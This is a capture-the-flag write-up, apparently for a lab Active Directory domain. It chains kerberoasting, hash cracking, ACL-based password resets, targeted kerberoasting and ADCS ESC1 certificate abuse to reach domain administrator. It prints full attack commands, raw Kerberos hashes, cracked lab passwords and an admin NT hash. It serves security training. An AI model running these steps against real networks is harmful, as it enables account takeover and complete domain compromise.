- Assume breach creds

<img width="1333" height="590" alt="image" src="https://github.com/user-attachments/assets/4630bcd0-a678-4713-850a-613a9afcd93e" />

<br>

```
faraday:hacksmarter123
```
<br>


- enumerating smb server

<img width="1568" height="203" alt="image" src="https://github.com/user-attachments/assets/c5c6154c-792b-4023-a0ee-85177bec8623" />

since we have credentials already so we can enumerate shares 
<br>
- kerberoasting 

<img width="2559" height="433" alt="image" src="https://github.com/user-attachments/assets/bdb8f48f-293e-42a7-9a09-b9f33121de08" />

first attack we try out is kerberoasting, cause we already have creds. we got a tgs hash of user `alt.svc`
<br>
- cracking the hash with hashcat 

<img width="2554" height="1174" alt="image" src="https://github.com/user-attachments/assets/e16ae87b-77e5-4231-aa5a-eccf5ef5ad28" />

we cracked the tgs hash for user `alt.svc`

```
alt.svc:babygirl1
```
<br>
- Domain data collection and analysis with bloodhound 

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Arasaka]
└─$ bloodhound-ce-python -u alt.svc -p 'babygirl1' -d hacksmarter.local -ns 10.0.23.89 -c All --zip                                                                                                                                                                                                                       
INFO: BloodHound.py for BloodHound Community Edition
INFO: Found AD domain: hacksmarter.local
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: [Errno Connection error (dc01.hacksmarter.local:88)] [Errno -2] Name or service not known
INFO: Connecting to LDAP server: dc01.hacksmarter.local
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.hacksmarter.local
INFO: Found 16 users
INFO: Found 52 groups
INFO: Found 2 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.hacksmarter.local
INFO: Done in 00M 52S
INFO: Compressing output into 20261202093120_bloodhound.zip
```
<br>
<img width="1738" height="941" alt="image" src="https://github.com/user-attachments/assets/f9450d76-0f10-4f0b-873b-9bdabd13a2c1" />

When analyzing with bloodhound searching for ACLs, we can see user `alt.svc` has GenericAll acl abuse right on user `yorinobu`
<br>
- Abusing GenericWrite ACL 

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Arasaka]
└─$ net rpc password "Yorinobu" "newP@ssword2026" -U 'hacksmarter.local/alt.svc%babygirl1' -S '10.0.23.89'


┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Arasaka]
└─$ nxc smb 10.0.23.89 -u Yorinobu -p 'newP@ssword2026'                                                  
SMB         10.0.23.89      445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:hacksmarter.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.23.89      445    DC01             [+] hacksmarter.local\Yorinobu:newP@ssword2026
```
first we change the password for user `Yorinobu` and we authenticate successfully.

<br>
- Further Analysis

<img width="1442" height="539" alt="image" src="https://github.com/user-attachments/assets/934183eb-7de3-4f89-bb1e-cf6a764c95df" />

we can see `yorinobu` has genericwrite acl abuse on `soulkiller.svc`.
<br>
- Abusing GenericWrite 

```
python /home/n16hth4wk/Documents/AD-Tools/targetedKerberoast/targetedKerberoast.py -v -d 'hacksmarter.local' -u 'Yorinobu' -p 'newP@ssword2026' --dc-ip 10.0.23.89
```
<br>
<img width="2560" height="475" alt="image" src="https://github.com/user-attachments/assets/a5ae4254-e7e0-4a34-879e-db6910351dde" />

using targetedkerberoast.py, we got user `soulkiller.svc` krb5tgs hash which we can crack offline.

```bash
┌──(venv)─(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Arasaka]
└─$ python /home/n16hth4wk/Documents/AD-Tools/targetedKerberoast/targetedKerberoast.py -v -d 'hacksmarter.local' -u 'Yorinobu' -p 'newP@ssword2026' --dc-ip 10.0.23.89
[*] Starting kerberoast attacks
[*] Fetching usernames from Active Directory with LDAP
[+] Printing hash for (alt.svc)
$krb5tgs$23$*alt.svc$HACKSMARTER.LOCAL$hacksmarter.local/alt.svc*$cea93048d88e29efa34398f9ab6afcc7$7dbc2db3364030ccd72d386f6f9da1b76f9bcf8a168743af55d9ff12a3cfacf919010b721ad9a4e001e29dd7a7002b8b846a122a6ee8e69c76e72029405fbc790223e18ae87655ed08a4067c1716e2093b5fc1f749f257d8d6ea414673fb80c567dd7dd58d821543190fdbc099b1475de2705084a651c80abe09c21a92142a35d7e09479f9fdcb9e23fdbc3692c5dcdedaf39e80291dbbe925dccc99b42ec14c76c5ca982290c021d0da3c6706bcb65bc0c63517efafcc624f22058fa35a85a1fe971a210dfbabef46726adadf4ef4c031808e49f9f566cdeed637397631c18474174f90454b8fb53946fb2b5b4c89958016a56457c8b4b2d83441af948f31d1e271ecaa6d38c9951b19b11c22ec09cb36abe951a609eccc09c307565c3d7e598a709183798d9108226a24656170723c5961d461f740c5d5199040659a9295a93b203ddd7e31edd07264937d1fc5f43fc91ede4e71b9975e759d90653da2a283148829f4f0f955193c96d70f92d475636e6f61eee9263cee9b589e0e3f5138acfa6e178e376c690e380ce3a6a5d7430ad13cfa05fa23d741f65aa4099665eee3fbe2ac7bb6236f9986713af37f1ece6c7f60cef4c183443ef98f61d055cbd78c21eb61996aef1ea3d0b086c0636c12c7f5e22884145330218108b5fbedb90d4e7ac2ee583f3309423e7155e144d9e96a190f9d0bbc5c9fb3029cad1b087102b5f0e1dee7ca0716667752dff969966260c164e4a4e2d324e48ecc71e25f377997b5c28bc9142636bbb72ecd26a9450e653c4b79ca3666eb6454b6985e81f03fcfef651f9bb64725f7f5697224009b28c33c264e6f76248dcd2ea4c6a0f5cc549791650c12d5d6feac83ac5b1f9e67807c89948361684140e713d76c870d69d28c54fc4526c43261958ddf7445c0589140513b26499c098baf27f759854e0e1387644ec4eaad6401731c167a6433229603325cc68f0aaa62f8ba63a5caec6822f3156c873143a6a5ba9d937f767d6c92d381b2e54fef13ce829dabb0b1725821e4a5fc5bc7b47f9520ea61cc092e7771d489b45f31c1036dc87d71c3e98540defd15a210cf438f320e5b2563d328c20c3962c3c0769023efacff8f530cf42fe1e535aa596093ee5f7d983846e1359dbf479a2acf73e39f74892cea7737e04593ae77f69f2ba781fa8ca99c6b845647684a7fe2deddc9c2a623e3cd66cc0489e0cd62f71bfe040c5e7fb69a39335e7f75f7e1ba7daf7b8f41fb8691c68c969077fe65dc1188916c5a90a1f9d8448c50e5c3dcf8d593dc01d1c046e6a91c0a3ab17b40ed3ac1aee337212f58461d88f999d14afcc4566fc4ef92be26a5be74b3049342f8275e56ce1c9ddf09ef35e119a25a2c4210b53600280749c4b82b48a9ebdb06b9cb3cad13d76f6a73700a4b8de31c7f577c35d02b9d92d5374f5c61a26dd68e143594614336b59f22363a033940ff38e82c8d8d0d712da8c342387c284ec8718436ae31e366db1560f675c14f539e45a9fcc8922ddd3d0b95aa9671437de9c7349569e96f188cfbba0de735b7e39a8735
[VERBOSE] SPN added successfully for (Soulkiller.svc)
[+] Printing hash for (Soulkiller.svc)
$krb5tgs$23$*Soulkiller.svc$HACKSMARTER.LOCAL$hacksmarter.local/Soulkiller.svc*$31b709b307fae79232ef39a973609a91$50245af63fbaa09e5177c37b09821b955543d9f2ec1bb2dcae87dd23a68f528adc5225a5989eb38b6e5cafd2bfd00a0ff86d0d2f1fbf21d80ebf2bfffb0d9f9e51517f7ba4f545d84d078e3f008e0ec39c619d8ebf29314466c297ebabd2d46e0072d6ae43bfdea9608723e34ccc9b039bd75a8191081d18e8f05e9c3a68295456dbd281cb55655e1340417cf1bf429afabab27e4efce486804ea57c818f2834bb318a6ef389ce4cbdd20d836f18e23ab39610afe4b72c9e1027c665f143a24789a4995c9657336bdcaa35b4eab54bb1ef519fb0c8cd8288959f007c1aa592c13d1e5fecb7c038a63b739fcf12785777f2141e1cd04f910d2d19d7378dad4c7c6bf7d87875f176f33f8fa7d02571ea46c629b2a1b4feceab2e6272cf4d3a3eec46f624c53d4e102ec9b0db4d98f49378daae07392074efe650473a7bb8c3acb7bfcacfa8b872ffa4f5a58be9a2ab333e16a4249653a3765de1bba238aa1e97e779ca650900fdb2b60c335ea245e308640afc70e47152360586776617ef0d3a32a62d8736f25e75142022a6555269d0674089dbc23a02638aab99d272e72b0ece2fcd2ce3a247e4bc3d0a34419940428b776060c1c1e2a8fc37ee6afb9ba62711364720b98c43e346d546faf55b8e6adb3459efcf4ef411a1a0db46542cd26ae66a7abca148dcc2cff6478b9718ca1c4d92b96b5942d2756d5b94e8d4e6a0fe2f70f0e091a020fbb25ca6c9304cce3592b3a3f0ec5237ebb135f7b2fb38ef71ffe99c5b7bdebe738ced9860593d0c643478f373b7920a08e6d2890d21cf99b19ad5a1993d58d2395e034fcc76eae7f7eda0a470455a65b4abff7bf3bc7f735110005182caa62f32380b2326f1e6671ee753d34f1d8f375a4e1c76bacfd3067cc1c1f8cbe150c9ac7ec5d935a8e42c7ba3f2bbf923038447de60adffcfae9351fb0b8376325b6502fc0977929dd0c2a4036cd7acd9e7d20ba26ae8b4bd200a5e3ca84143072a5dd8e2aad30585010e1e47af52c03ef086a12b2e81029e2a958018dfb54959043914b30a914169977b1e39d7972dc30f92757e5422565eea3a27e93ef9db2428aaf188f2303f5d1c922777805ab9e13c049021d4dcc103895af800d47ab4531fb42742a19eaacb752d7566f5b9e4cce95e1ffcc8e8f5e64854f50ee272348a2d13697ef6fd517ac2d71d24733a6d1e0bbab6a5e632c704622e294293f2b94e692430bb25c7e31a24b248fe098da4afbe0a8274f5fb73cb2a3caec6e5d4213251652f8c215790c15c7a695e7d8df985aee73e7ba4e19b8bb2e7a316122d0b6b9f07080285ff67ea856701390965bf230b475b3ded900006ca766249434d1769138599872afcf6f438135f9273e4d7d739985c6f2950d74a522036b59c2829528b8efaed94e0d4b2ba061ef5aacfab37218108cf946cf99fa57262acfe6fda7d07f7927ddf23662ebcb5a2944f0e0c25c8448148939888a5ccb48da6565d7579781281c61653b7bf4755e32906d36b342a6008f9eb2521e98f0577ed4ec72fcab28b368926e520dce0a00c4fb5ef
[VERBOSE] SPN removed successfully for (Soulkiller.svc)
```
<br>

- Cracking the hash 

<img width="1413" height="1189" alt="image" src="https://github.com/user-attachments/assets/d6011ba7-8c68-43ff-9581-55c991c7387f" />


```
Soulkiller.svc:MYpassword123#
```
<br>

- Checking for ADCS vulnerability 

```shell
certipy find -u Soulkiller.svc -p 'MYpassword123#' -dc-ip 10.0.23.89 -stdout -vulnerable
```
<br>
<img width="1226" height="1421" alt="image" src="https://github.com/user-attachments/assets/f29431a4-097b-487a-b8e5-b620f8b510e2" />

we can see the domain is vuln to ESC1. 

<br>
- Exploiting ESC1

```bash
certipy req -u Soulkiller.svc -p 'MYpassword123#' -ca hacksmarter-DC01-CA -template AI_Takeover -upn Administrator@hacksmarter.local -dc-ip 10.0.23.89
```
<br>
<img width="1441" height="215" alt="image" src="https://github.com/user-attachments/assets/2b5b49e5-855b-48c1-9707-b68e128af2af" />

we got admin pfx certificate. 
<br>

<img width="1141" height="223" alt="image" src="https://github.com/user-attachments/assets/81a23225-17f5-4b9d-97ec-5a8a94c00ed9" />

Trying to extract ntlm hash from the pfx file, we got an error password expired. 
<br>

- Trying another way 

<img width="1228" height="632" alt="image" src="https://github.com/user-attachments/assets/c819b1ff-70bb-4ea6-806c-a56e3f837e36" />

checking back in bloodhound, to enumerate other Administrator accounts we can see another administrator `the_emperor`.
<br>
```
certipy req -u Soulkiller.svc -p 'MYpassword123#' -ca hacksmarter-DC01-CA -template AI_Takeover -upn the_emperor@hacksmarter.local -dc-ip 10.0.23.89
```
request new admin pfx cert file 
<br>
- Extracting new admin hash

```bash
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Arasaka]
└─$ certipy auth -pfx the_emperor.pfx -dc-ip 10.0.23.89 
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'the_emperor@hacksmarter.local'
[*] Using principal: 'the_emperor@hacksmarter.local'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'the_emperor.ccache'
[*] Wrote credential cache to 'the_emperor.ccache'
[*] Trying to retrieve NT hash for 'the_emperor'
[*] Got hash for 'the_emperor@hacksmarter.local': aad3b435b51404eeaad3b435b51404ee:d87640b0d83dc7f90f5f30bd6789b133
```
we got the ntlm hash for admin user `the_emperor`
<br>

<img width="1547" height="84" alt="image" src="https://github.com/user-attachments/assets/8033f504-4c54-460c-a170-bf0e17da4173" />

Authenticating using nxc with the cred, we are administrator!!!.
<br>
<img width="1115" height="734" alt="image" src="https://github.com/user-attachments/assets/1367f1aa-a68c-4b18-b4ef-eea3e8523bd2" />

we got the root flag
<br><br>

<img width="1487" height="664" alt="image" src="https://github.com/user-attachments/assets/abd16777-b211-448c-a4f0-05de7d96f571" />

We are through 😉 easy peasy.





